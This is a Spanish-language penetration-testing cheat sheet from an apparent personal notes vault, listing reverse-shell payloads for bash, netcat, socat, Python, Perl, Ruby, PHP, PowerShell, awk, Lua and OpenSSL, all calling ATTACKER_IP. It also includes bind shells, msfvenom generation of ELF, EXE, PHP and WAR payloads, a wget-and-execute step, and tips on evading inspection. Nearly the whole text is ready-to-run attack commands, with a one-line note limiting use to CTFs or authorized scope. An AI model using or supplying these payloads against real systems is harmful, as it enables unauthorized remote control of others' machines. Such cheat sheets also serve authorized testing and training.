---
tags: [pentest, reverse-shells, payloads, netcat, bash, python]
---

# Reverse Shells - Matriz de Payloads

Complemento de [[05-REVERSE-SHELLS/Listeners y Payloads|Listeners y Payloads]] y [[05-REVERSE-SHELLS/Shell Upgrades|Shell Upgrades]]. **Solo en CTFs, labs propios o scope autorizado.**

> `ATTACKER_IP` = tu IP; `LPORT` = puerto del listener (`nc -lvnp LPORT`).

## Listener (elige uno)

```sh
nc -lvnp 4444
rlwrap nc -lvnp 4444                 # añade historial y flechas
ncat -lvnp 4444 --ssl                # cifrado (ncat propio)
socat -d -d TCP-LISTEN:4444,reuseaddr,fork STDOUT
```

## Bash / sh / POSIX

```bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
/bin/sh -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
0<&196;exec 196<>/dev/tcp/ATTACKER_IP/4444; sh <&196 >&196 2>&196
```

## Netcat / Ncat / Socat

```sh
nc -e /bin/sh ATTACKER_IP 4444
nc -e /bin/bash ATTACKER_IP 4444
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc ATTACKER_IP 4444 >/tmp/f
ncat ATTACKER_IP 4444 -e /bin/sh
socat TCP:ATTACKER_IP:4444 EXEC:/bin/sh
# Con TTY completa (recomendado si socat está instalado):
socat TCP:ATTACKER_IP:4444 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane
```

## Python / Perl / Ruby / PHP

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

```perl
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

```ruby
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("ATTACKER_IP",4444);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

```php
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

## PowerShell / Windows (lab autorizado)

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -c "$c=New-Object System.Net.Sockets.TCPClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"
```

Ver la versión legible en [[05-REVERSE-SHELLS/Listeners y Payloads|Listeners y Payloads]].

## Otros lenguajes y utilidades

```sh
# awk
awk 'BEGIN{s="/inet/tcp/0/ATTACKER_IP/4444";while((s|&getline c)>0){while(c&&(c|&getline)>0)print|&s;close(c)}}'
# Lua
lua -e 'local s=require("socket");local c=s.tcp():connect("ATTACKER_IP",4444);os.execute("/bin/sh <&3 >&3 2>&3")'
# Java (ver msfvenom jsp_shell_reverse_tcp)
# OpenSSL cifrado (listener: openssl req -x509 -newkey rsa:2048 -keyout k.pem -out c.pem -days 1 -nodes; openssl s_server -quiet -key k.pem -cert c.pem -port 4444)
openssl s_client -quiet -connect ATTACKER_IP:4444 | /bin/sh
```

## Bind shell (si el objetivo no puede salir)

```sh
# En el objetivo:
nc -lvnp 4444 -e /bin/sh
# En tu máquina:
nc TARGET 4444
```

## Generación con msfvenom

```sh
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o shell.elf
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f exe -o shell.exe
msfvenom -p php/reverse_php LHOST=ATTACKER_IP LPORT=4444 -f raw -o shell.php
msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f war -o shell.war
```

## Servir el binario al objetivo

```sh
python3 -m http.server 8000
# objetivo:
wget http://ATTACKER_IP:8000/shell.elf -O /tmp/s && chmod +x /tmp/s && /tmp/s
```

## Escoger el payload correcto

| Situación | Elección |
|---|---|
| `nc -e` disponible | `nc -e /bin/sh` (rápido, sin TTY) |
| `socat` disponible | `socat ... EXEC:/bin/bash,pty,...` (TTY completa directa) |
| Solo bash + `/dev/tcp` | `bash -i >& /dev/tcp/...` |
| Necesitas estabilidad / Ctrl+C | Upgrade a TTY: [[Shell Upgrades]] |
| Evadir inspección básica | Ofuscación / SSL (`ncat --ssl`, `openssl s_client`) solo en lab |
| Windows con PowerShell | `powershell -enc <base64 UTF-16LE>` |

Ver [[05-REVERSE-SHELLS/Listeners y Payloads|Listeners y Payloads]] y [[05-REVERSE-SHELLS/Shell Upgrades|Shell Upgrades]].
